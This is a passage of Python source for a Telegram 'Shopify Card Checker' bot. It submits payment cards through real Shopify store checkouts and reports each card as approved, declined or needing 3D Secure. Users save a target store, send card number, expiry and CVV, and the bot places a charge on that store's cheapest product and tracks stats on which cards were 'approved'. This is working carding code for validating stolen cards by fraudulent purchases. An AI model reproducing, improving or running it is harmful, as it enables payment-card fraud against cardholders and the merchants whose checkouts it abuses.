__typename}__typename}groupType targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}...on PurchaseOrderBundleLineComponent{stableId quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}__typename}deliveryExpectations{__typename brandedPromise{name logoUrl handle lightThemeLogoUrl darkThemeLogoUrl __typename}deliveryStrategyHandle deliveryExpectationPresentmentTitle{short long __typename}returnability{returnable __typename}}payment{...on PurchaseOrderPaymentTerms{billingAddress{__typename...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}}paymentLines{amount{amount currencyCode __typename}postPaymentMessage dueAt paymentMethod{...on DirectPaymentMethod{sessionId paymentMethodIdentifier vaultingAgreement creditCard{brand lastDigits __typename}billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomerCreditCardPaymentMethod{brand displayLastDigits token deletable defaultPaymentMethod requiresCvvConfirmation firstDigits billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on PurchaseOrderGiftCardPaymentMethod{balance{amount currencyCode __typename}code __typename}...on WalletPaymentMethod{name walletContent{...on ShopPayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}sessionToken paymentMethodIdentifier paymentMethod paymentAttributes __typename}...on PaypalWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}email payerId token expiresAt __typename}...on ApplePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}data signature version __typename}...on GooglePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}signature signedMessage protocolVersion __typename}...on FacebookPayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}containerData containerId mode __typename}...on ShopifyInstallmentsWalletContent{autoPayEnabled billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}disclosureDetails{evidence id type __typename}installmentsToken sessionToken creditCard{brand lastDigits __typename}__typename}__typename}__typename}...on WalletsPlatformPaymentMethod{name walletParams __typename}...on LocalPaymentMethod{paymentMethodIdentifier name displayName billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}additionalParameters{...on IdealPaymentMethodParameters{bank __typename}__typename}__typename}...on PaymentOnDeliveryMethod{additionalDetails paymentInstructions paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on OffsitePaymentMethod{paymentMethodIdentifier name billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on ManualPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on DeferredPaymentMethod{orderingIndex displayName __typename}...on PaypalBillingAgreementPaymentMethod{token billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on RedeemablePaymentMethod{redemptionSource redemptionContent{...on CustomRedemptionContent{redemptionAttributes{key value __typename}maskedIdentifier paymentMethodIdentifier __typename}...on StoreCreditRedemptionContent{storeCreditAccountId __typename}__typename}__typename}...on CustomOnsitePaymentMethod{paymentMethodIdentifier name __typename}__typename}__typename}__typename}__typename}buyerIdentity{...on PurchaseOrderBuyerIdentityTerms{contactMethod{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}marketingConsent{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}__typename}customer{__typename...on GuestProfile{presentmentCurrency countryCode market{id handle __typename}__typename}...on DecodedCustomerProfile{id presentmentCurrency fullName firstName lastName countryCode email imageUrl acceptsMarketing acceptsSmsMarketing acceptsEmailMarketing ordersCount phone __typename}...on BusinessCustomerProfile{checkoutExperienceConfiguration{editableShippingAddress __typename}id presentmentCurrency fullName firstName lastName acceptsMarketing acceptsSmsMarketing acceptsEmailMarketing countryCode imageUrl email ordersCount phone market{id handle __typename}__typename}}purchasingCompany{company{id externalId name __typename}contact{locationCount __typename}location{id externalId name deposit __typename}__typename}__typename}merchandise{taxesIncluded merchandiseLines{stableId legacyFee merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}lineComponents{...PurchaseOrderBundleLineComponent __typename}quantity{__typename...on PurchaseOrderMerchandiseQuantityByItem{items __typename}}recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}lineAmount{__typename amount currencyCode}__typename}__typename}tax{totalTaxAmountV2{__typename amount currencyCode}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}discounts{lines{...PurchaseOrderDiscountLineFragment __typename}__typename}legacyRepresentProductsAsFees totalSavings{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}legacySubtotalBeforeTaxesShippingAndFees{amount currencyCode __typename}legacyAggregatedMerchandiseTermsAsFees{title description total{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}landedCostDetails{incotermInformation{incoterm reason __typename}__typename}optionalDuties{buyerRefusesDuties refuseDutiesPermitted __typename}dutiesIncluded tip{tipLines{amount{amount currencyCode __typename}__typename}__typename}hasOnlyDeferredShipping note{customAttributes{key value __typename}message __typename}shopPayArtifact{optIn{vaultPhone __typename}__typename}recurringTotals{fixedPrice{amount currencyCode __typename}fixedPriceCount interval intervalCount recurringPrice{amount currencyCode __typename}title __typename}checkoutTotalBeforeTaxesAndShipping{__typename amount currencyCode}checkoutTotal{__typename amount currencyCode}checkoutTotalTaxes{__typename amount currencyCode}subtotalBeforeReductions{__typename amount currencyCode}deferredTotal{amount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}dueAt subtotalAmount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}taxes{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}__typename}metafields{key namespace value valueType:type __typename}}fragment ProductVariantSnapshotMerchandiseDetails on ProductVariantSnapshot{variantId options{name value __typename}productTitle title productUrl untranslatedTitle untranslatedSubtitle sellingPlan{name id digest deliveriesPerBillingCycle prepaid subscriptionDetails{billingInterval billingIntervalCount billingMaxCycles deliveryInterval deliveryIntervalCount __typename}__typename}deferredAmount{amount currencyCode __typename}digest giftCard image{altText one:url(transform:{maxWidth:64,maxHeight:64})two:url(transform:{maxWidth:128,maxHeight:128})four:url(transform:{maxWidth:256,maxHeight:256})__typename}price{amount currencyCode __typename}productId productType properties{...MerchandiseProperties __typename}requiresShipping sku taxCode taxable vendor weight{unit value __typename}__typename}fragment MerchandiseProperties on MerchandiseProperty{name value{...on MerchandisePropertyValueString{string:value __typename}...on MerchandisePropertyValueInt{int:value __typename}...on MerchandisePropertyValueFloat{float:value __typename}...on MerchandisePropertyValueBoolean{boolean:value __typename}...on MerchandisePropertyValueJson{json:value __typename}__typename}visible __typename}fragment DiscountDetailsFragment on Discount{...on CustomDiscount{title description presentationLevel allocationMethod targetSelection targetType signature signatureUuid type value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on CodeDiscount{title code presentationLevel allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on DiscountCodeTrigger{code __typename}...on AutomaticDiscount{presentationLevel title allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}__typename}fragment PurchaseOrderBundleLineComponent on PurchaseOrderBundleLineComponent{stableId merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderDiscountLineFragment on PurchaseOrderDiscountLine{discount{...DiscountDetailsFragment __typename}lineAmount{amount currencyCode __typename}deliveryAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}merchandiseAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}__typename}',
                        'variables': {
                            'receiptId': receipt_id,
                            'sessionToken': session_token,
                        },
                        'operationName': 'PollForReceipt'
                    }
                    
                    for poll_attempt in range(10):
                        await asyncio.sleep(3)
                        poll_response = await session.post(graphql_url, headers=graphql_headers, json=poll_payload)
                        
                        if poll_response.status_code == 200:
                            poll_data = poll_response.json()
                            receipt = poll_data.get('data', {}).get('receipt', {})
                            
                            if receipt.get('__typename') == 'ProcessedReceipt' or 'orderIdentity' in receipt:
                                order_id = receipt.get('orderIdentity', {}).get('id', 'N/A')
                                result_text = f"✅ <b>APPROVED - {formatted_cc}</b>\n"
                                result_text += f"💰 <b>Amount:</b> ${price}\n"
                                result_text += f"📦 <b>Order ID:</b> <code>{order_id}</code>\n"
                                result_text += f"💳 <b>Card:</b> {card_type}"
                                detail_text = f"\n\n🔍 <b>Details:</b>\n"
                                detail_text += f"🏷️ <b>Product:</b> {product_title[:50]}\n"
                                detail_text += f"💵 <b>Price:</b> ${price}\n"
                                detail_text += f"🔢 <b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                                detail_text += f"📅 <b>Exp:</b> {mon}/{year}\n"
                                detail_text += f"🌐 <b>Site:</b> {urlparse(site_url).netloc}"
                                return result_text + detail_text, None
                            
                            elif receipt.get('__typename') == 'ActionRequiredReceipt':
                                result_text = f"🟡 <b>3DS REQUIRED - {formatted_cc}</b>\n"
                                result_text += f"💰 <b>Amount:</b> ${price}\n"
                                result_text += f"<i>3D Secure verification needed</i>"
                                detail_text = f"\n\n🔍 <b>Details:</b>\n"
                                detail_text += f"🏷️ <b>Product:</b> {product_title[:50]}\n"
                                detail_text += f"💵 <b>Price:</b> ${price}\n"
                                detail_text += f"🔢 <b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                                detail_text += f"📅 <b>Exp:</b> {mon}/{year}\n"
                                detail_text += f"🌐 <b>Site:</b> {urlparse(site_url).netloc}"
                                return result_text + detail_text, None
                            
                            elif receipt.get('__typename') == 'FailedReceipt':
                                err_code = receipt.get('processingError', {}).get('code', 'UNKNOWN')
                                result_text = f"❌ <b>DECLINED - {formatted_cc}</b>\n"
                                result_text += f"<code>Error: {err_code}</code>"
                                detail_text = f"\n\n🔍 <b>Details:</b>\n"
                                detail_text += f"🏷️ <b>Product:</b> {product_title[:50]}\n"
                                detail_text += f"💵 <b>Price:</b> ${price}\n"
                                detail_text += f"🔢 <b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                                detail_text += f"📅 <b>Exp:</b> {mon}/{year}\n"
                                detail_text += f"🌐 <b>Site:</b> {urlparse(site_url).netloc}"
                                return result_text + detail_text, None
                
                elif completion.get('errors'):
                    errors = completion['errors']
                    error_codes = [e.get('code') for e in errors if 'code' in e]
                    result_text = f"❌ <b>DECLINED - {formatted_cc}</b>\n"
                    result_text += f"<code>Error: {', '.join(error_codes)}</code>"
                    detail_text = f"\n\n🔍 <b>Details:</b>\n"
                    detail_text += f"🏷️ <b>Product:</b> {product_title[:50]}\n"
                    detail_text += f"💵 <b>Price:</b> ${price}\n"
                    detail_text += f"🔢 <b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                    detail_text += f"📅 <b>Exp:</b> {mon}/{year}\n"
                    detail_text += f"🌐 <b>Site:</b> {urlparse(site_url).netloc}"
                    return result_text + detail_text, None
                
                elif completion.get('reason'):
                    result_text = f"❌ <b>DECLINED - {formatted_cc}</b>\n"
                    result_text += f"<code>Reason: {completion['reason']}</code>"
                    detail_text = f"\n\n🔍 <b>Details:</b>\n"
                    detail_text += f"🏷️ <b>Product:</b> {product_title[:50]}\n"
                    detail_text += f"💵 <b>Price:</b> ${price}\n"
                    detail_text += f"🔢 <b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                    detail_text += f"📅 <b>Exp:</b> {mon}/{year}\n"
                    detail_text += f"🌐 <b>Site:</b> {urlparse(site_url).netloc}"
                    return result_text + detail_text, None
            
            return f"⚠️ <b>UNKNOWN - {formatted_cc}</b>\n<code>HTTP {graphql_response.status_code}</code>", None
            
        except httpx.TimeoutException:
            return None, "Operation timed out! Site might be slow."
        except Exception as e:
            return None, f"Unexpected error: {str(e)}"

def main_menu_keyboard():
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn1 = types.InlineKeyboardButton("📌 Set Site", callback_data="setsite")
    btn2 = types.InlineKeyboardButton("💳 Check Card", callback_data="sh")
    btn3 = types.InlineKeyboardButton("📊 Stats", callback_data="stats")
    btn4 = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USERNAME.replace('@', '')}")
    btn5 = types.InlineKeyboardButton("🆘 Help", callback_data="help")
    btn6 = types.InlineKeyboardButton("🔄 Reset", callback_data="reset")
    markup.add(btn1, btn2, btn3, btn4, btn5, btn6)
    return markup

def back_button():
    markup = types.InlineKeyboardMarkup()
    btn = types.InlineKeyboardButton("◀️ Main Menu", callback_data="main_menu")
    markup.add(btn)
    return markup

@bot.message_handler(commands=['start'])
def send_welcome(message):
    user_first = message.from_user.first_name
    welcome_text = f"""
<b>🚀 SHOPIFY CARD CHECKER BOT</b>

Hello <b>{user_first}</b>!

<b>🤖 This bot allows you to check cards on Shopify sites.</b>

━━━━━━━━━━━━━━━━━━━━━━
<b>📌 USAGE:</b>

1️⃣ <b>/setsite URL</b> - Save site
2️⃣ <b>/sh CARD|MM|YY|CVV</b> - Check card

━━━━━━━━━━━━━━━━━━━━━━
<b>💳 EXAMPLE:</b>
<code>/sh 5306914932131024|02|28|388</code>

<b>📢 CHANNEL:</b> {CHANNEL_USERNAME}
"""
    
    try:
        bot.send_message(message.chat.id, welcome_text, parse_mode='HTML', reply_markup=main_menu_keyboard(), disable_web_page_preview=True)
    except:
        bot.send_message(message.chat.id, welcome_text, parse_mode='HTML', reply_markup=main_menu_keyboard(), disable_web_page_preview=True)

@bot.message_handler(commands=['menu'])
def send_menu(message):
    bot.send_message(message.chat.id, "<b>📋 Main Menu</b>", parse_mode='HTML', reply_markup=main_menu_keyboard())

@bot.callback_query_handler(func=lambda call: True)
def callback_query(call):
    if call.data == "main_menu":
        bot.edit_message_text(
            "<b>📋 Main Menu</b>\nPlease select an option:",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=main_menu_keyboard()
        )
    
    elif call.data == "setsite":
        bot.edit_message_text(
            "<b>📌 SET SITE</b>\n\n"
            "Please send the Shopify site URL you want to save.\n\n"
            "<b>Example:</b> <code>https://cmwstockshop.myshopify.com</code>\n\n"
            "<i>Note: Site must use Shopify infrastructure.</i>",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=back_button()
        )
        bot.register_next_step_handler_by_chat_id(call.message.chat.id, process_site_input)
    
    elif call.data == "sh":
        user_data = get_user_data(call.from_user.id)
        if not user_data.get('site'):
            bot.answer_callback_query(call.id, "❌ You must save a site first!", show_alert=True)
            return
        
        bot.edit_message_text(
            "<b>💳 CARD CHECK</b>\n\n"
            f"<b>Saved Site:</b> <code>{user_data['site']}</code>\n\n"
            "Please send the card information to check.\n\n"
            "<b>Format:</b> <code>CARD|MM|YY|CVV</code>\n"
            "<b>Example:</b> <code>5306914932131024|02|28|388</code>\n\n"
            "<i>Year can be 2 or 4 digits.</i>",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=back_button()
        )
        bot.register_next_step_handler_by_chat_id(call.message.chat.id, process_card_input)
    
    elif call.data == "stats":
        user_data = get_user_data(call.from_user.id)
        site = user_data.get('site', 'No site saved')
        cards = user_data.get('checked_cards', [])
        
        stats_text = f"""
<b>📊 YOUR STATISTICS</b>

<b>👤 User:</b> {call.from_user.first_name}
<b>🆔 ID:</b> <code>{call.from_user.id}</code>

━━━━━━━━━━━━━━━━━━━━━━
<b>🌐 Saved Site:</b> 
<code>{site}</code>

<b>💳 Checked Cards:</b> {len(cards)}

<b>✅ Approved:</b> {sum(1 for c in cards if '✅' in c.get('result', ''))}
<b>❌ Declined:</b> {sum(1 for c in cards if '❌' in c.get('result', ''))}
<b>🟡 3DS:</b> {sum(1 for c in cards if '🟡' in c.get('result', ''))}
"""
        
        if cards:
            stats_text += "\n━━━━━━━━━━━━━━━━━━━━━━\n"
            stats_text += "<b>📋 LAST 5 CARDS:</b>\n"
            for card in cards[-5:]:
                emoji = "✅" if "✅" in card.get('result', '') else "❌" if "❌" in card.get('result', '') else "🟡" if "🟡" in card.get('result', '') else "⚠️"
                stats_text += f"{emoji} {card.get('card', 'N/A')} - {card.get('time', '')[:10]}\n"
        
        markup = types.InlineKeyboardMarkup()
        btn1 = types.InlineKeyboardButton("💳 Check Card", callback_data="sh")
        btn2 = types.InlineKeyboardButton("🔄 Reset", callback_data="reset")
        markup.add(btn1, btn2)
        
        bot.edit_message_text(
            stats_text,
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=markup
        )
    
    elif call.data == "help":
        help_text = f"""
<b>🆘 HELP MENU</b>

<b>📌 COMMANDS:</b>

• <b>/start</b> - Start the bot
• <b>/menu</b> - Show main menu
• <b>/setsite URL</b> - Save site
• <b>/sh CARD|MM|YY|CVV</b> - Check card
• <b>/stats</b> - View statistics

<b>💡 TIPS:</b>
• Card format: <code>NUMBER|MM|YY|CVV</code>
• Year: Can be 23 or 2023 format
• Month: 2 digits (01-12)

<b>📢 CHANNEL:</b> {CHANNEL_USERNAME}
"""
        bot.edit_message_text(
            help_text,
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=back_button(),
            disable_web_page_preview=True
        )
    
    elif call.data == "reset":
        data = load_user_data()
        user_id = str(call.from_user.id)
        if user_id in data:
            data[user_id] = {
                'site': None,
                'product_info': None,
                'session_data': {},
                'checked_cards': []
            }
            save_user_data(data)
        
        bot.answer_callback_query(call.id, "✅ Your data has been reset!", show_alert=False)
        
        bot.edit_message_text(
            "<b>✅ DATA RESET</b>\n\nYou can now save a new site.",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='HTML',
            reply_markup=main_menu_keyboard()
        )

@bot.message_handler(commands=['setsite'])
def set_site_command(message):
    try:
        parts = message.text.split(maxsplit=1)
        if len(parts) < 2:
            bot.reply_to(message,
                        "<b>❌ ERROR</b>\n\n"
                        "Please enter the site URL!\n\n"
                        "<b>Example:</b> <code>/setsite https://cmwstockshop.myshopify.com</code>",
                        parse_mode='HTML')
            return
        
        site_url = parts[1].strip()
        process_site_input(message, site_url)
    except Exception as e:
        bot.reply_to(message, f"<b>❌ Error:</b> {str(e)}", parse_mode='HTML')

def process_site_input(message, site_url=None):
    if not site_url:
        site_url = message.text.strip()
    
    if not site_url.startswith(('http://', 'https://')):
        site_url = 'https://' + site_url
    
    wait_msg = bot.reply_to(message,
                           f"<b>🔍 CHECKING SITE</b>\n\n"
                           f"<code>{site_url}</code>\n\n"
                           f"⏳ Please wait...",
                           parse_mode='HTML')
    
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        product_info, error = loop.run_until_complete(check_site_products(site_url))
        loop.close()
        
        if error:
            bot.edit_message_text(
                f"<b>❌ ERROR</b>\n\n<code>{error}</code>",
                message.chat.id,
                wait_msg.message_id,
                parse_mode='HTML',
                reply_markup=back_button()
            )
            return
        
        update_user_data(message.from_user.id, 'site', site_url)
        update_user_data(message.from_user.id, 'product_info', product_info)
        
        success_text = f"""
<b>✅ SITE SUCCESSFULLY SAVED!</b>

━━━━━━━━━━━━━━━━━━━━━━
<b>📦 LOWEST PRICE PRODUCT:</b>

<b>🏷️ Product:</b> <code>{product_info['title']}</code>
<b>💰 Price:</b> <b>${product_info['price']}</b>
<b>📌 Variant:</b> <code>{product_info['variant_title']}</code>
<b>🆔 Product ID:</b> <code>{product_info['product_id']}</code>
<b>🆔 Variant ID:</b> <code>{product_info['variant_id']}</code>

━━━━━━━━━━━━━━━━━━━━━━
<b>💳 Now you can check cards with /sh command!</b>
"""
        
        markup = types.InlineKeyboardMarkup()
        btn1 = types.InlineKeyboardButton("💳 Check Card", callback_data="sh")
        btn2 = types.InlineKeyboardButton("📊 Statistics", callback_data="stats")
        btn3 = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USERNAME.replace('@', '')}")
        markup.add(btn1, btn2, btn3)
        
        bot.edit_message_text(
            success_text,
            message.chat.id,
            wait_msg.message_id,
            parse_mode='HTML',
            reply_markup=markup
        )
        
    except Exception as e:
        bot.edit_message_text(
            f"<b>❌ ERROR</b>\n\n<code>{str(e)}</code>",
            message.chat.id,
            wait_msg.message_id,
            parse_mode='HTML',
            reply_markup=back_button()
        )

@bot.message_handler(commands=['sh'])
def sh_command(message):
    try:
        parts = message.text.split(maxsplit=1)
        if len(parts) < 2:
            bot.reply_to(message,
                        "<b>❌ ERROR</b>\n\n"
                        "Please enter card information!\n\n"
                        "<b>Example:</b> <code>/sh 5306914932131024|02|28|388</code>",
                        parse_mode='HTML')
            return
        
        card_string = parts[1].strip()
        process_card_input(message, card_string)
    except Exception as e:
        bot.reply_to(message, f"<b>❌ Error:</b> {str(e)}", parse_mode='HTML')

def process_card_input(message, card_string=None):
    if not card_string:
        card_string = message.text.strip()
    
    user_data = get_user_data(message.from_user.id)
    site_url = user_data.get('site')
    
    if not site_url:
        bot.reply_to(message,
                    "<b>❌ ERROR</b>\n\n"
                    "You must save a site with <b>/setsite</b> first!",
                    parse_mode='HTML')
        return
    
    if '|' not in card_string or len(card_string.split('|')) != 4:
        bot.reply_to(message,
                    "<b>❌ INVALID FORMAT</b>\n\n"
                    "<b>Correct usage:</b>\n"
                    "<code>/sh 5306914932131024|02|28|388</code>\n\n"
                    "<b>Format:</b> CARD|MM|YY|CVV",
                    parse_mode='HTML')
        return
    
    cc_parts = card_string.split('|')
    formatted_cc = sh(cc_parts[0])
    card_check = scc4(cc_parts[0])
    card_type = card_check.get('type', 'Unknown') if card_check['status'] else 'Unknown'
    
    wait_msg = bot.reply_to(message,
                           f"<b>💳 CHECKING CARD</b>\n\n"
                           f"<b>Card:</b> <code>{formatted_cc}</code>\n"
                           f"<b>Type:</b> {card_type}\n"
                           f"<b>BIN:</b> <code>{card_check.get('bin', 'N/A')}</code>\n"
                           f"<b>Exp:</b> {cc_parts[1]}/{cc_parts[2]}\n"
                           f"<b>Site:</b> <code>{urlparse(site_url).netloc}</code>\n\n"
                           f"⏳ Processing... (30-60 seconds)",
                           parse_mode='HTML')
    
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        result, error = loop.run_until_complete(process_card(site_url, card_string, message.from_user.id))
        loop.close()
        
        if error:
            error_text = f"""
<b>❌ PROCESS FAILED</b>

<b>Card:</b> <code>{formatted_cc}</code>
<b>Error:</b> <code>{error}</code>

📢 <a href='https://t.me/{CHANNEL_USERNAME.replace('@', '')}'>{CHANNEL_USERNAME}</a>
"""
            bot.edit_message_text(
                error_text,
                message.chat.id,
                wait_msg.message_id,
                parse_mode='HTML',
                disable_web_page_preview=True
            )
            return
        
        markup = types.InlineKeyboardMarkup(row_width=2)
        btn1 = types.InlineKeyboardButton("💳 New Card", callback_data="sh")
        btn2 = types.InlineKeyboardButton("📊 Statistics", callback_data="stats")
        btn3 = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USERNAME.replace('@', '')}")
        btn4 = types.InlineKeyboardButton("🔄 Change Site", callback_data="setsite")
        markup.add(btn1, btn2, btn3, btn4)
        
        bot.edit_message_text(
            result,
            message.chat.id,
            wait_msg.message_id,
            parse_mode='HTML',
            reply_markup=markup,
            disable_web_page_preview=True
        )
        
    except Exception as e:
        bot.edit_message_text(
            f"<b>❌ ERROR</b>\n\n<code>{str(e)}</code>\n\n📢 <a href='https://t.me/{CHANNEL_USERNAME.replace('@', '')}'>{CHANNEL_USERNAME}</a>",
            message.chat.id,
            wait_msg.message_id,
            parse_mode='HTML',
            disable_web_page_preview=True
        )

@bot.message_handler(commands=['stats'])
def stats_command(message):
    user_data = get_user_data(message.from_user.id)
    site = user_data.get('site', 'No site saved')
    cards = user_data.get('checked_cards', [])
    
    stats_text = f"""
<b>📊 YOUR STATISTICS</b>

<b>👤 User:</b> {message.from_user.first_name}
<b>🆔 ID:</b> <code>{message.from_user.id}</code>

━━━━━━━━━━━━━━━━━━━━━━
<b>🌐 Saved Site:</b> 
<code>{site}</code>

<b>💳 Checked Cards:</b> {len(cards)}

<b>✅ Approved:</b> {sum(1 for c in cards if '✅' in c.get('result', ''))}
<b>❌ Declined:</b> {sum(1 for c in cards if '❌' in c.get('result', ''))}
<b>🟡 3DS:</b> {sum(1 for c in cards if '🟡' in c.get('result', ''))}
"""
    
    if cards:
        stats_text += "\n━━━━━━━━━━━━━━━━━━━━━━\n"
        stats_text += "<b>📋 LAST 5 CARDS:</b>\n"
        for card in cards[-5:]:
            emoji = "✅" if "✅" in card.get('result', '') else "❌" if "❌" in card.get('result', '') else "🟡" if "🟡" in card.get('result', '') else "⚠️"
            stats_text += f"{emoji} {card.get('card', 'N/A')} - {card.get('time', '')[:10]}\n"
    
    markup = types.InlineKeyboardMarkup()
    btn1 = types.InlineKeyboardButton("💳 Check Card", callback_data="sh")
    btn2 = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USERNAME.replace('@', '')}")
    markup.add(btn1, btn2)
    
    bot.reply_to(message, stats_text, parse_mode='HTML', reply_markup=markup)

@bot.message_handler(func=lambda message: True)
def handle_all(message):
    if not message.text.startswith('/'):
        bot.reply_to(message,
                    "<b>❌ Invalid message</b>\n\n"
                    "Use commands starting with /\n"
                    "Type /help for assistance.",
                    parse_mode='HTML')

if __name__ == "__main__":
    banner = f"""
{F}╔════════════════════════════════════════════════════╗
{X}║     SHOPIFY CARD CHECKER TELEGRAM BOT v3.0        ║
{F}║         Ready to Work | {CHANNEL_USERNAME}          ║
{F}╚════════════════════════════════════════════════════╝
    """
    print(banner)
    print(f"{F}Starting bot... Token: {BOT_TOKEN[:10]}...")
    print(f"{F}Channel: {CHANNEL_USERNAME}")
    print(f"{X}Bot is running! Press Ctrl+C to stop.")
    print(f"{C}" + "="*50)
    
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except KeyboardInterrupt:
        print(f"\n{O}Bot stopped.{Z}")
    except Exception as e:
        print(f"{O}Bot error: {e}{Z}")
        time.sleep(5)
        print(f"{F}Restarting bot...{Z}")
        bot.infinity_polling(timeout=60, long_polling_timeout=60)